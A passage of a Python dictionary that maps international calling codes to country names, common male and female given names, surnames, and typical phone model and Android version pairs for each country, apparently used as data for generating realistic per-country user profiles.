           [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "977": ("Nepal", ["Suman", "Bikash", "Prakash", "Rajan", "Santosh", "Deepak", "Nabin", "Sagar"],
            ["Sita", "Gita", "Anita", "Puja", "Rekha", "Sabina", "Muna", "Sarita"],
            ["Shrestha", "Thapa", "Gurung", "Magar", "Rai", "Limbu", "Karki", "Adhikari"],
            [("Redmi Note 10", "12"), ("SM-A125F", "11")]),
    "94": ("Sri Lanka", ["Kasun", "Nimal", "Chamara", "Dinesh", "Nuwan", "Sampath", "Tharindu", "Lahiru"],
           ["Nadeesha", "Dilini", "Sanduni", "Chathurika", "Ishara", "Thilini", "Kavindi", "Anjali"],
           ["Perera", "Fernando", "Silva", "Jayawardena", "Bandara", "Rathnayake", "Herath", "Dissanayake"],
           [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "86": ("China", ["Wei", "Ming", "Hao", "Jing", "Lei", "Yan", "Jian", "Xiu"],
           ["Mei", "Lan", "Xia", "Ying", "Li", "Fang", "Hong", "Juan"],
           ["Wang", "Li", "Zhang", "Liu", "Chen", "Yang", "Huang", "Zhao"],
           [("2211133C", "14"), ("PGT-AN10", "13")]),
    "81": ("Japan", ["Haruto", "Yuto", "Sota", "Ren", "Kaito", "Riku", "Takumi", "Daiki"],
           ["Yui", "Aoi", "Hina", "Sakura", "Rin", "Mei", "Yuna", "Mio"],
           ["Sato", "Suzuki", "Takahashi", "Tanaka", "Watanabe", "Ito", "Yamamoto", "Nakamura"],
           [("Pixel 8", "14"), ("SM-S911B", "14")]),
    "82": ("South Korea", ["Minjun", "Jihoon", "Seojun", "Doyoon", "Hyunwoo", "Jaehyun", "Taeyang", "Sungmin"],
           ["Seoyeon", "Jiwoo", "Hayoon", "Minseo", "Sua", "Chaewon", "Yerin", "Nayeon"],
           ["Kim", "Lee", "Park", "Choi", "Jung", "Kang", "Cho", "Yoon"],
           [("SM-S911N", "14"), ("Pixel 8", "14")]),
    "1": ("United States", ["James", "Michael", "David", "Chris", "Daniel", "Ryan", "Kevin", "Brian"],
          ["Emily", "Ashley", "Jessica", "Sarah", "Amanda", "Megan", "Lauren", "Rachel"],
          ["Smith", "Johnson", "Williams", "Brown", "Jones", "Miller", "Davis", "Wilson"],
          [("Pixel 8", "14"), ("SM-S911U", "14")]),
    "44": ("United Kingdom", ["Oliver", "Harry", "Jack", "George", "Charlie", "Thomas", "James", "Alfie"],
           ["Sophie", "Olivia", "Amelia", "Isla", "Emily", "Poppy", "Ella", "Grace"],
           ["Smith", "Jones", "Taylor", "Brown", "Wilson", "Evans", "Thomas", "Roberts"],
           [("Pixel 8 Pro", "14"), ("SM-S916B", "14")]),
    "62": ("Indonesia", ["Budi", "Agus", "Rizky", "Andi", "Dimas", "Fajar", "Bayu", "Hendra"],
           ["Siti", "Dewi", "Putri", "Ayu", "Rina", "Intan", "Lestari", "Maya"],
           ["Saputra", "Wijaya", "Pratama", "Hidayat", "Kusuma", "Santoso", "Nugroho", "Setiawan"],
           [("CPH2385", "13"), ("Redmi 10A", "11")]),
    "63": ("Philippines", ["Jose", "Mark", "Carlo", "Miguel", "Paolo", "Angelo", "Rafael", "Joshua"],
           ["Maria", "Angel", "Jasmine", "Nicole", "Andrea", "Camille", "Bea", "Kristine"],
           ["Santos", "Reyes", "Cruz", "Bautista", "Garcia", "Mendoza", "Torres", "Flores"],
           [("V2204", "12"), ("Redmi 9A", "10")]),
    "84": ("Vietnam", ["Minh", "Hung", "Tuan", "Duc", "Long", "Nam", "Hieu", "Khanh"],
           ["Linh", "Lan", "Huong", "Mai", "Thao", "Ngoc", "Trang", "Hanh"],
           ["Nguyen", "Tran", "Le", "Pham", "Hoang", "Vu", "Dang", "Bui"],
           [("SM-A135F", "12"), ("Redmi Note 11", "12")]),
    "66": ("Thailand", ["Somchai", "Niran", "Kittipong", "Anan", "Prasert", "Chai", "Wichai", "Somsak"],
           ["Suda", "Malee", "Pim", "Nok", "Kanya", "Araya", "Siriporn", "Duangjai"],
           ["Srisuk", "Chaiyaporn", "Wongsawat", "Thongchai", "Rattanakorn", "Suwan", "Boonmee", "Saelim"],
           [("SM-A135F", "13"), ("Redmi 10C", "11")]),
    "60": ("Malaysia", ["Ahmad", "Muhammad", "Amir", "Hafiz", "Syafiq", "Danial", "Farhan", "Iqbal"],
           ["Nur", "Siti", "Aisyah", "Farah", "Syazwani", "Amira", "Hani", "Zara"],
           ["Abdullah", "Ibrahim", "Rahman", "Yusof", "Osman", "Hamid", "Ismail", "Zainal"],
           [("SM-A135F", "13"), ("Redmi Note 11", "12")]),
    "65": ("Singapore", ["Wei Jie", "Jun Hao", "Kai Wen", "Marcus", "Daryl", "Ethan", "Ryan", "Shawn"],
           ["Jia Min", "Hui Ling", "Siew Ling", "Michelle", "Charmaine", "Rachel", "Grace", "Serene"],
           ["Tan", "Lim", "Lee", "Ng", "Ong", "Goh", "Chua", "Wong"],
           [("SM-S911B", "14"), ("Pixel 8", "14")]),
    "95": ("Myanmar", ["Aung", "Kyaw", "Zaw", "Min", "Htet", "Naing", "Soe", "Tun"],
           ["Su", "Hnin", "Ei", "Thiri", "Moe", "Nandar", "Khin", "Myat"],
           ["Oo", "Aye", "Hlaing", "Lwin", "Thein", "Maung", "Myint", "Win"],
           [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "855": ("Cambodia", ["Sokha", "Dara", "Vichea", "Rithy", "Sopheak", "Borey", "Kosal", "Piseth"],
            ["Sophea", "Chantha", "Bopha", "Sreyneang", "Davy", "Kunthea", "Sreymom", "Nary"],
            ["Sok", "Chea", "Heng", "Lim", "Kim", "Meas", "Nou", "Pech"],
            [("Redmi 9A", "10"), ("SM-A035F", "12")]),
    "234": ("Nigeria", ["Chinedu", "Emeka", "Tunde", "Segun", "Ibrahim", "Musa", "Kelechi", "Femi"],
            ["Ngozi", "Amaka", "Funke", "Aisha", "Chioma", "Temitope", "Blessing", "Halima"],
            ["Okafor", "Adeyemi", "Balogun", "Eze", "Okonkwo", "Adeleke", "Nwosu", "Ogunleye"],
            [("Tecno CK6", "12"), ("itel A665L", "11")]),
    "254": ("Kenya", ["Brian", "Kevin", "Dennis", "Collins", "Peter", "Samuel", "Victor", "George"],
            ["Faith", "Mercy", "Grace", "Joy", "Cynthia", "Brenda", "Wanjiru", "Akinyi"],
            ["Kamau", "Otieno", "Mwangi", "Ochieng", "Kipchoge", "Njoroge", "Mutua", "Ouma"],
            [("Tecno KE5", "11"), ("Infinix X665", "12")]),
    "233": ("Ghana", ["Kwame", "Kofi", "Yaw", "Kojo", "Akwasi", "Kwabena", "Nana", "Ebenezer"],
            ["Ama", "Akosua", "Adwoa", "Abena", "Yaa", "Efua", "Grace", "Comfort"],
            ["Mensah", "Owusu", "Boateng", "Asante", "Agyemang", "Osei", "Adjei", "Appiah"],
            [("Tecno KG5", "11"), ("itel A665L", "11")]),
    "27": ("South Africa", ["Thabo", "Sipho", "Johan", "Pieter", "Lungile", "Mandla", "Andile", "Bongani"],
           ["Thandi", "Nomvula", "Lerato", "Zanele", "Anelisa", "Karabo", "Michelle", "Chantel"],
           ["Dlamini", "Nkosi", "Botha", "Van Wyk", "Mokoena", "Khumalo", "Pretorius", "Ndlovu"],
           [("SM-A047F", "13"), ("moto g54", "13")]),
    "20": ("Egypt", ["Ahmed", "Mohamed", "Mahmoud", "Omar", "Youssef", "Karim", "Tarek", "Hassan"],
           ["Fatma", "Aya", "Nour", "Salma", "Hoda", "Mariam", "Dina", "Rana"],
           ["Abdelaziz", "Elsayed", "Hassan", "Ibrahim", "Mostafa", "Fahmy", "Gaber", "Shawky"],
           [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "966": ("Saudi Arabia", ["Abdullah", "Faisal", "Khalid", "Sultan", "Nawaf", "Turki", "Majed", "Bandar"],
            ["Noura", "Reem", "Sara", "Lama", "Hessa", "Maha", "Dana", "Abeer"],
            ["Alqahtani", "Alharbi", "Alotaibi", "Alshehri", "Alzahrani", "Alghamdi", "Almutairi", "Aldosari"],
            [("SM-S911B", "14"), ("Pixel 8", "14")]),
    "971": ("United Arab Emirates", ["Omar", "Rashid", "Hamdan", "Saif", "Saeed", "Majid", "Khalifa", "Faisal"],
            ["Latifa", "Mariam", "Shamma", "Alia", "Noora", "Hind", "Maitha", "Salama"],
            ["Almazrouei", "Alnuaimi", "Alshamsi", "Alfalasi", "Almarri", "Alsuwaidi", "Alketbi", "Alzaabi"],
            [("SM-S911B", "14"), ("Pixel 7a", "14")]),
    "90": ("Turkey", ["Mehmet", "Mustafa", "Ahmet", "Emre", "Burak", "Can", "Kemal", "Yusuf"],
           ["Ayse", "Fatma", "Elif", "Zeynep", "Merve", "Esra", "Derya", "Selin"],
           ["Yilmaz", "Kaya", "Demir", "Sahin", "Celik", "Yildiz", "Aydin", "Ozturk"],
           [("SM-A135F", "13"), ("Redmi Note 12", "13")]),
    "98": ("Iran", ["Ali", "Reza", "Hossein", "Amir", "Mohammad", "Saeed", "Hamid", "Mehdi"],
           ["Zahra", "Maryam", "Fatemeh", "Narges", "Leila", "Sara", "Parisa", "Nasrin"],
           ["Hosseini", "Ahmadi", "Mohammadi", "Rezaei", "Karimi", "Moradi", "Jafari", "Rahimi"],
           [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "7": ("Russia / Kazakhstan", ["Ivan", "Dmitry", "Sergey", "Alexey", "Nikolay", "Andrey", "Pavel", "Mikhail"],
          ["Anna", "Elena", "Olga", "Tatiana", "Natalia", "Irina", "Svetlana", "Yulia"],
          ["Ivanov", "Petrov", "Smirnov", "Kuznetsov", "Popov", "Sokolov", "Lebedev", "Kozlov"],
          [("SM-A135F", "13"), ("Redmi Note 11", "12")]),
    "380": ("Ukraine", ["Oleksandr", "Andriy", "Serhiy", "Dmytro", "Volodymyr", "Mykola", "Taras", "Bohdan"],
            ["Oksana", "Iryna", "Kateryna", "Natalia", "Olena", "Yulia", "Svitlana", "Anna"],
            ["Shevchenko", "Kovalenko", "Bondarenko", "Tkachenko", "Kravchenko", "Melnyk", "Boyko", "Koval"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "49": ("Germany", ["Lukas", "Jonas", "Leon", "Felix", "Maximilian", "Paul", "Tim", "Jan"],
           ["Anna", "Lena", "Julia", "Lea", "Sophie", "Marie", "Laura", "Hannah"],
           ["Muller", "Schmidt", "Schneider", "Fischer", "Weber", "Meyer", "Wagner", "Becker"],
           [("Pixel 8", "14"), ("SM-S911B", "14")]),
    "33": ("France", ["Lucas", "Hugo", "Louis", "Gabriel", "Jules", "Antoine", "Maxime", "Thomas"],
           ["Emma", "Lea", "Chloe", "Manon", "Camille", "Julie", "Sarah", "Laura"],
           ["Martin", "Bernard", "Dubois", "Thomas", "Robert", "Richard", "Petit", "Durand"],
           [("SM-S911B", "14"), ("Pixel 7a", "14")]),
    "39": ("Italy", ["Luca", "Marco", "Andrea", "Matteo", "Alessandro", "Davide", "Simone", "Federico"],
           ["Giulia", "Sara", "Chiara", "Francesca", "Martina", "Alessia", "Valentina", "Elisa"],
           ["Rossi", "Russo", "Ferrari", "Esposito", "Bianchi", "Romano", "Colombo", "Ricci"],
           [("SM-A135F", "13"), ("Pixel 7", "14")]),
    "34": ("Spain", ["Javier", "Carlos", "Miguel", "Alejandro", "Pablo", "Daniel", "Sergio", "Adrian"],
           ["Maria", "Lucia", "Paula", "Laura", "Marta", "Ana", "Elena", "Carmen"],
           ["Garcia", "Rodriguez", "Martinez", "Lopez", "Sanchez", "Perez", "Gomez", "Fernandez"],
           [("SM-A047F", "13"), ("Redmi Note 12", "13")]),
    "55": ("Brazil", ["Joao", "Pedro", "Lucas", "Matheus", "Gabriel", "Rafael", "Bruno", "Felipe"],
           ["Maria", "Ana", "Juliana", "Camila", "Fernanda", "Larissa", "Beatriz", "Amanda"],
           ["Silva", "Santos", "Oliveira", "Souza", "Lima", "Pereira", "Costa", "Ferreira"],
           [("moto g54", "13"), ("SM-A047F", "13")]),
    "52": ("Mexico", ["Jose", "Juan", "Luis", "Carlos", "Miguel", "Diego", "Fernando", "Ricardo"],
           ["Maria", "Guadalupe", "Fernanda", "Daniela", "Ana", "Sofia", "Valeria", "Camila"],
           ["Hernandez", "Garcia", "Martinez", "Lopez", "Gonzalez", "Perez", "Rodriguez", "Sanchez"],
           [("moto g54", "13"), ("SM-A047F", "13")]),
    "54": ("Argentina", ["Santiago", "Mateo", "Lautaro", "Nicolas", "Facundo", "Tomas", "Agustin", "Franco"],
           ["Sofia", "Valentina", "Camila", "Martina", "Lucia", "Julieta", "Florencia", "Micaela"],
           ["Gonzalez", "Rodriguez", "Fernandez", "Lopez", "Martinez", "Gomez", "Diaz", "Perez"],
           [("SM-A135F", "13"), ("Redmi Note 11", "12")]),
    "57": ("Colombia", ["Andres", "Santiago", "Juan", "Felipe", "Camilo", "Sebastian", "Diego", "Julian"],
           ["Valentina", "Camila", "Isabella", "Daniela", "Mariana", "Laura", "Sara", "Juliana"],
           ["Rodriguez", "Gomez", "Gonzalez", "Martinez", "Lopez", "Garcia", "Perez", "Sanchez"],
           [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "48": ("Poland", ["Jakub", "Kacper", "Szymon", "Antoni", "Filip", "Jan", "Michal", "Piotr"],
           ["Zofia", "Julia", "Zuzanna", "Hanna", "Maja", "Lena", "Oliwia", "Amelia"],
           ["Nowak", "Kowalski", "Wisniewski", "Wojcik", "Kowalczyk", "Kaminski", "Lewandowski", "Zielinski"],
           [("SM-A135F", "13"), ("Redmi Note 11", "12")]),
    "31": ("Netherlands", ["Daan", "Sem", "Milan", "Levi", "Luuk", "Bram", "Thijs", "Ruben"],
           ["Emma", "Julia", "Sophie", "Anna", "Lotte", "Sanne", "Fleur", "Eva"],
           ["De Jong", "Jansen", "De Vries", "Van Dijk", "Bakker", "Visser", "Smit", "Meijer"],
           [("SM-S911B", "14"), ("Pixel 8", "14")]),
    "61": ("Australia", ["Jack", "Oliver", "William", "Noah", "Thomas", "Liam", "Cooper", "Hunter"],
           ["Charlotte", "Olivia", "Amelia", "Isla", "Mia", "Ava", "Grace", "Chloe"],
           ["Smith", "Jones", "Williams", "Brown", "Wilson", "Taylor", "Nguyen", "Martin"],
           [("Pixel 8", "14"), ("SM-S911B", "14")]),
    "64": ("New Zealand", ["Liam", "Oliver", "Jack", "Noah", "Charlie", "Lucas", "Mason", "Tane"],
           ["Charlotte", "Isla", "Amelia", "Olivia", "Ruby", "Maia", "Aria", "Sophie"],
           ["Smith", "Wilson", "Brown", "Taylor", "Walker", "King", "Harris", "Thompson"],
           [("SM-A135F", "13"), ("Pixel 7a", "14")]),
    "229": ("Benin", ["Koffi", "Gilles", "Romaric", "Martial", "Serge", "Wilfried", "Rodrigue", "Yannick"],
            ["Aurelie", "Nadege", "Clarisse", "Sandrine", "Carine", "Estelle", "Mireille", "Solange"],
            ["Houngbedji", "Ahanhanzo", "Dossou", "Gandonou", "Zinsou", "Ahouansou", "Tossou", "Kpadonou"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "93": ("Afghanistan", ["Ahmad", "Mohammad", "Tariq", "Fazel", "Hamid", "Karim", "Dawood", "Farhad"],
           ["Zarmina", "Nilofar", "Soraya", "Laila", "Parwana", "Shabnam", "Freshta", "Malalai"],
           ["Ahmadi", "Mohammadi", "Karimi", "Noori", "Rahimi", "Hosseini", "Safi", "Hashimi"],
           [("Redmi 10A", "11"), ("SM-A047F", "12")]),
    "213": ("Algeria", ["Mohamed", "Yacine", "Amine", "Karim", "Riad", "Sofiane", "Walid", "Bilal"],
            ["Amina", "Yasmine", "Meriem", "Ines", "Sara", "Kenza", "Rania", "Nour"],
            ["Benali", "Boudiaf", "Mansouri", "Bouzid", "Cherif", "Rahmani", "Hadj", "Khelifi"],
            [("SM-A047F", "12"), ("Redmi Note 11", "12")]),
    "244": ("Angola", ["Jose", "Paulo", "Antonio", "Manuel", "Carlos", "Domingos", "Andre", "Rui"],
            ["Maria", "Ana", "Isabel", "Teresa", "Beatriz", "Esperanca", "Carla", "Lucia"],
            ["Silva", "Santos", "Ferreira", "Pereira", "Costa", "Rodrigues", "Fernandes", "Martins"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "297": ("Aruba", ["Kevin", "Dylan", "Bryan", "Carlos", "Joshua", "Ryan", "Daniel", "Nathan"],
            ["Nicole", "Kimberly", "Rachel", "Stephanie", "Vanessa", "Ashley", "Melissa", "Naomi"],
            ["Croes", "Eman", "Oduber", "Kelly", "Ras", "Lacle", "Wever", "Lampe"],
            [("Pixel 7", "13"), ("SM-A135F", "13")]),
    "994": ("Azerbaijan", ["Elvin", "Tural", "Orkhan", "Kamran", "Rashad", "Farid", "Elnur", "Vusal"],
            ["Nigar", "Aysel", "Gunay", "Laman", "Fidan", "Narmin", "Sabina", "Zahra"],
            ["Aliyev", "Mammadov", "Huseynov", "Hasanov", "Guliyev", "Quliyev", "Rzayev", "Abdullayev"],
            [("Redmi Note 11", "12"), ("SM-A135F", "13")]),
    "375": ("Belarus", ["Aliaksandr", "Dzmitry", "Siarhei", "Artsiom", "Maksim", "Kiryl", "Pavel", "Yauhen"],
            ["Hanna", "Volha", "Katsiaryna", "Maryia", "Anastasiya", "Tatsiana", "Darya", "Palina"],
            ["Kaval", "Novik", "Mazur", "Volkau", "Kravtsov", "Sokol", "Moroz", "Zaitsev"],
            [("Redmi Note 11", "12"), ("SM-A135F", "12")]),
    "32": ("Belgium", ["Lucas", "Liam", "Louis", "Noah", "Arthur", "Jules", "Victor", "Mateo"],
           ["Emma", "Olivia", "Louise", "Mila", "Alice", "Elena", "Chloé", "Noor"],
           ["Peeters", "Janssens", "Maes", "Jacobs", "Mertens", "Willems", "Claes", "Goossens"],
           [("Pixel 8", "14"), ("SM-S911B", "14")]),
    "591": ("Bolivia", ["Mateo", "Diego", "Carlos", "Luis", "Juan", "Andres", "Gabriel", "Daniel"],
            ["Camila", "Valentina", "Valeria", "Sofia", "Daniela", "Andrea", "Natalia", "Lucia"],
            ["Mamani", "Quispe", "Flores", "Condori", "Vargas", "Rojas", "Gomez", "Chavez"],
            [("Redmi 10A", "11"), ("SM-A047F", "12")]),
    "226": ("Burkina Faso", ["Issa", "Moussa", "Boureima", "Ousmane", "Adama", "Seydou", "Abdoul", "Souleymane"],
            ["Fatimata", "Awa", "Mariam", "Aminata", "Zoe", "Bintou", "Salimata", "Kadidia"],
            ["Ouedraogo", "Kabore", "Sawadogo", "Zongo", "Ilboudo", "Compaore", "Traore", "Kone"],
            [("Tecno CK6", "12"), ("itel A665L", "11")]),
    "257": ("Burundi", ["Jean", "Pierre", "Eric", "Emmanuel", "Pascal", "Patrick", "Didier", "Olivier"],
            ["Marie", "Diane", "Chantal", "Claudine", "Grace", "Aline", "Nadine", "Sandrine"],
            ["Niyonzima", "Ndayishimiye", "Hakizimana", "Nsengiyumva", "Manirakiza", "Nkundimana", "Bizimana", "Habonimana"],
            [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "237": ("Cameroon", ["Jean", "Paul", "Eric", "Franck", "Cedric", "Stephane", "Boris", "Lionel"],
            ["Marie", "Vanessa", "Carine", "sandrine", "Clarisse", "Christelle", "Nadia", "Grace"],
            ["Nguema", "Mbarga", "Tchoua", "Fotso", "Kamga", "Essomba", "Ndi", "Etoa"],
            [("Tecno CK6", "12"), ("SM-A047F", "12")]),
    "236": ("Central African Republic", ["Jean", "Paul", "Serge", "Rodrigue", "Gilles", "Patrick", "Didier", "Martial"],
            ["Marie", "Claire", "Christelle", "Nadège", "Clarisse", "Aurelie", "Solange", "Carine"],
            ["Koyamba", "Ngouyombo", "Banguida", "Mbolinani", "Zongo", "Kombet", "Gbagba", "Kpana"],
            [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "269": ("Comoros", ["Ali", "Ahmed", "Mohamed", "Saïd", "Soilihi", "Moussa", "Hassani", "Djaffar"],
            ["Fatima", "Amina", "Zainab", "Halima", "Noura", "Mariam", "Salma", "Hafsa"],
            ["Soilihi", "Mohamed", "Ali", "Ahmed", "Hassani", "Moussa", "Said", "Abdallah"],
            [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "243": ("DR Congo", ["Jean", "Patrick", "Christian", "Jonathan", "David", "Junior", " Yannick", "Cedric"],
            ["Grace", "Gloria", " Deborah", "Divine", "Sarah", "Naomie", "Rachel", "Miriam"],
            ["Kabongo", "Kabila", "Kalala", "Mukendi", "Tshibangu", "Mbuyi", "Kasongo", "Ilunga"],
            [("Tecno CK6", "12"), ("itel A665L", "11")]),
    "593": ("Ecuador", ["Mateo", "Sebastian", "Carlos", "Juan", "Diego", "Andres", "Daniel", "David"],
            ["Maria", "Valentina", "Camila", "Sofia", "Valeria", "Daniela", "Andrea", "Paula"],
            ["Zambrano", "Vera", "Mendoza", "Quintero", "Garcia", "Ponce", "Reyes", "Castro"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "240": ("Equatorial Guinea", ["Juan", "Carlos", "Javier", "Miguel", "Santiago", "Alejandro", "Pedro", "Luis"],
            ["Maria", "Carmen", "Isabel", "Teresa", "Ana", "Lucia", "Elena", "Patricia"],
            ["Nsue", "Obiang", "Ela", "Mba", "Nguema", "Ondó", "Esono", "Ayecaba"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "251": ("Ethiopia", ["Dawit", "Abebe", "Yohannes", "Biniyam", "Samuel", "Bereket", "Henok", "Natnael"],
            ["Tigist", "Selam", "Meron", "Hanna", "Bethelhem", "Rahel", "Mahlet", "Eden"],
            ["Kebede", "Alemu", "Bekele", "Tadesse", "Haile", "Girma", "Mengistu", "Worku"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "995": ("Georgia", ["Giorgi", "Levan", "Luka", "Nika", "Davit", "Irakli", "Saba", "Tornike"],
            ["Nino", "Mariam", "Elene", "Ana", "Tamta", "Ketevan", "Salome", "Tekla"],
            ["Beridze", "Kapanadze", "Gelashvili", "Maisuradze", "Abashidze", "Lomidze", "Tsiklauri", "Japaridze"],
            [("Redmi Note 11", "12"), ("SM-A135F", "13")]),
    "30": ("Greece", ["Georgios", "Ioannis", "Konstantinos", "Dimitrios", "Nikolaos", "Panagiotis", "Christos", "Vasileios"],
           ["Maria", "Eleni", "Aikaterini", "Vasiliki", "Sofia", "Dimitra", "Georgia", "Christina"],
           ["Papadopoulos", "Vasileiou", "Georgiou", "Nikolaou", "Karagiannis", "Pappas", "Vlachos", "Antoniou"],
           [("SM-A135F", "13"), ("Pixel 7a", "14")]),
    "224": ("Guinea", ["Mamadou", "Alpha", "Ibrahima", "Ousmane", "Abdoulaye", "Mohamed", "Amadou", "Thierno"],
            ["Fatoumata", "Aissatou", "Mariama", "Kadiatou", "Hawa", "Maimouna", "Djenabou", "Safiatou"],
            ["Barry", "Diallo", "Camara", "Bah", "Soumah", "Sylla", "Keita", "conde"],
            [("Tecno CK6", "12"), ("itel A665L", "11")]),
    "245": ("Guinea-Bissau", ["Carlos", "Joao", "Antonio", "Domingos", "Braima", "Ansumane", "Mamadou", "Ibrahima"],
            ["Maria", "Fatima", "Isabel", "Awa", "Binta", "Teresa", "Ana", "Lucia"],
            [" Mendes", "Da Silva", "Camara", "Balde", "Seidi", "Correia", "Nhaga", "Gomes"],
            [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "509": ("Haiti", ["Jean", "Pierre", "Junior", "Ricardo", "David", "Mackenson", "Stevenson", "Wilson"],
            ["Marie", "Christelle", "Naomie", "Vanessa", "Daphnee", "Stephanie", "Ketia", "Roodlyne"],
            ["Jean", "Pierre", "Joseph", "Louis", "Charles", "Baptiste", "Michel", "Saint"],
            [("Redmi 10A", "11"), ("SM-A047F", "12")]),
    "504": ("Honduras", ["Jose", "Carlos", "Luis", "Juan", "Marvin", "Oscar", "Kevin", "Daniel"],
            ["Maria", "Ana", "Andrea", "Daniela", "Valeria", "Sofia", "Paola", "Gabriela"],
            ["Lopez", "Hernandez", "Martinez", "Flores", "Mejia", "Castillo", "Reyes", "Pineda"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "964": ("Iraq", ["Ali", "Mustafa", "Ahmed", "Mohammed", "Hussein", "Hassan", "Zaid", "Abbas"],
            ["Zahra", "Fatima", "Zainab", "Maryam", "Noor", "Hawraa", "Sarah", "Ruqaya"],
            ["Al-Ali", "Al-Jubouri", "Al-Dulaimi", "Al-Tamimi", "Al-Moussawi", "Al-Obaidi", "Al-Shammar", "Al-Khatib"],
            [("Redmi Note 11", "12"), ("SM-A135F", "13")]),
    "972": ("Israel", ["Noam", "Ori", "Eitan", "Daniel", "Yonatan", "Itai", "Omer", "Lior"],
            ["Maya", "Noa", "Tamar", "Yael", "Shira", "Roni", "Michal", "Adi"],
            ["Cohen", "Levi", "Mizrahi", "Peretz", "Biton", "Dahan", "Avraham", "Friedman"],
            [("Pixel 8", "14"), ("SM-S911B", "14")]),
    "225": ("Ivory Coast", ["Kouassi", "Koffi", "Konan", "Yao", "Kouadio", "Amani", "Bamba", "Coulibaly"],
            ["Awa", "Mariam", "Fatoumata", "Aminata", "Adjara", "Grace", "Akissi", "Amenan"],
            ["Kouame", "Coulibaly", "Konate", "Diabate", "Bamba", "Toure", "Kone", "Traore"],
            [("Tecno CK6", "12"), ("SM-A047F", "12")]),
    "962": ("Jordan", ["Mohammad", "Ahmad", "Omar", "Tariq", "Zaid", "Yousef", "Hamza", "Khaled"],
            ["Leen", "Layan", "Jana", "Nour", "Sara", "Haya", "Tala", "Rama"],
            ["Al-Masri", "Al-Awamleh", "Al-Majali", "Al-Tarawneh", "Al-Qudah", "Al-Smadi", "Al-Zoubi", "Al-Hourani"],
            [("Redmi Note 11", "12"), ("SM-A135F", "13")]),
    "383": ("Kosovo", ["Besnik", "Arben", "Driton", "Lirim", "Valon", "Agron", "Kreshnik", "Blerim"],
            ["Albana", "Blerta", "Donika", "Arta", "Vlora", "Drita", "Teuta", "Shpresa"],
            ["Krasniqi", "Gashi", "Berisha", "Morina", "Rexha", "Hoti", "Bytyqi", "Halili"],
            [("Redmi Note 11", "12"), ("SM-A135F", "13")]),
    "965": ("Kuwait", ["Abdullah", "Mohammad", "Faisal", "Khalid", "Yousef", "Bader", "Ali", "Fahad"],
            ["Fatima", "Noura", "Hessa", "Sara", "Reem", "Dana", "Maha", "Lulwa"],
            ["Al-Mutairi", "Al-Rashidi", "Al-Ajmi", "Al-Dhafiri", "Al-Harbi", "Al-Otaibi", "Al-Enezi", "Al-Sabah"],
            [("SM-S911B", "14"), ("Pixel 8", "14")]),
    "996": ("Kyrgyzstan", ["bekzat", "Aibek", "Nursultan", "Azamat", "Ulan", "Timur", "Ruslan", "Mirlan"],
            ["Aizada", "Meerim", "Cholpon", "Aiperi", "Nazira", "Bermet", "Kanykei", "Jazgul"],
            ["Osmonov", "Toktogulov", "Sadykov", "Omurov", "Asanov", "Isakov", "Kadyrov", "Sultanov"],
            [("Redmi Note 11", "12"), ("SM-A135F", "12")]),
    "856": ("Laos", ["Souksavanh", "Khamphoui", "Bounmy", "Vilay", "Somsack", "Phoutthasone", "Thong", "Xay"],
            ["Noy", "Kham", "Maliphone", "Phonepasong", "Seng", "Chanthasone", "Vong", "Keo"],
            ["Phommasane", "Keovongsa", "Vongphachanh", "Sounthavong", "Bounsou", "Douangmala", "Thammavong", "Sayavong"],
            [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "961": ("Lebanon", ["Charbel", "Elie", "Mohammad", "Ali", "Hussein", "Georges", "Jad", "Karim"],
            ["Maya", "nour", "Sarah", "Chloé", "Layla", "Rima", "Zeinab", "Yara"],
            ["Haddad", "Khoury", "Sleiman", "Saad", "Mansour", "Aoun", "Fares", "Nassar"],
            [("SM-A135F", "13"), ("Redmi Note 11", "12")]),
    "218": ("Libya", ["Mohamed", "Ahmed", "Ali", "Mahmoud", "Omar", "Tariq", "Usama", "Salem"],
            ["Fatima", "Aisha", "Noor", "Mariam", "Huda", "Salma", "Zainab", "Rania"],
            ["Al-Misrati", "Al-Zawi", "Al-Ghariani", "Al-Magarief", "Al-Werfalli", "Al-Tarhuni", "Al-Qaddafi", "Al-Kikli"],
            [("SM-A047F", "12"), ("Redmi 10A", "11")]),
    "261": ("Madagascar", ["Hery", "Andry", "Toky", "Feno", "Mamy", "Rado", "Tiana", "Tahiry"],
            ["Fanja", "Miora", "Hasina", "Voni", "Sahondra", "Rova", "Ny Aina", "Soa"],
            ["Rakoto", "Randria", "Ravelo", "Razafy", "Andriamana", "Rajaonarison", "Rasolofo", "Ratsimba"],
            [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "265": ("Malawi", ["Chisomo", "Kondwani", "Chimwemwe", "Tiwonge", "Madalitso", "Blessings", "Gift", " Hastings"],
            ["Chisomo", "Chimwemwe", "Thandiwe", "Grace", "Mercy", "Faith", "Beatrice", "Ruth"],
            ["Banda", "Phiri", "Mwale", "Jere", "Nyirenda", "Mbewe", "Tembo", "Kamanga"],
            [("Redmi 10A", "11"), ("SM-A035F", "12")]),
    "960": ("Maldives", ["Ahmed", "Mohamed", "Ali", "Hassan", "Ibrahim", "Hussain", "Abdulla", "Adam"],
            ["Aminath", "Aishath", "Fathimath", "Mariyam", "Hawwa", "Khadeeja", "Zeenath", "Shafeeqa"],
            ["Mohamed", "Ali", "Hassan", "Ibrahim", "Ahmed", "Hussain", "Abdulla", "Adam"],
            [("SM-A135F", "13"), ("Pixel 7a", "14")]),
    "223": ("Mali", ["Moussa", "Mamadou", "Modibo", "Oumar", "Amadou", "Sekou", "Boubacar", "Adama"],
            ["Fatoumata", "Mariam", "Awa", "Aminata", "Kadiatou", "Hawa", "Djeneba", "Bintou"],
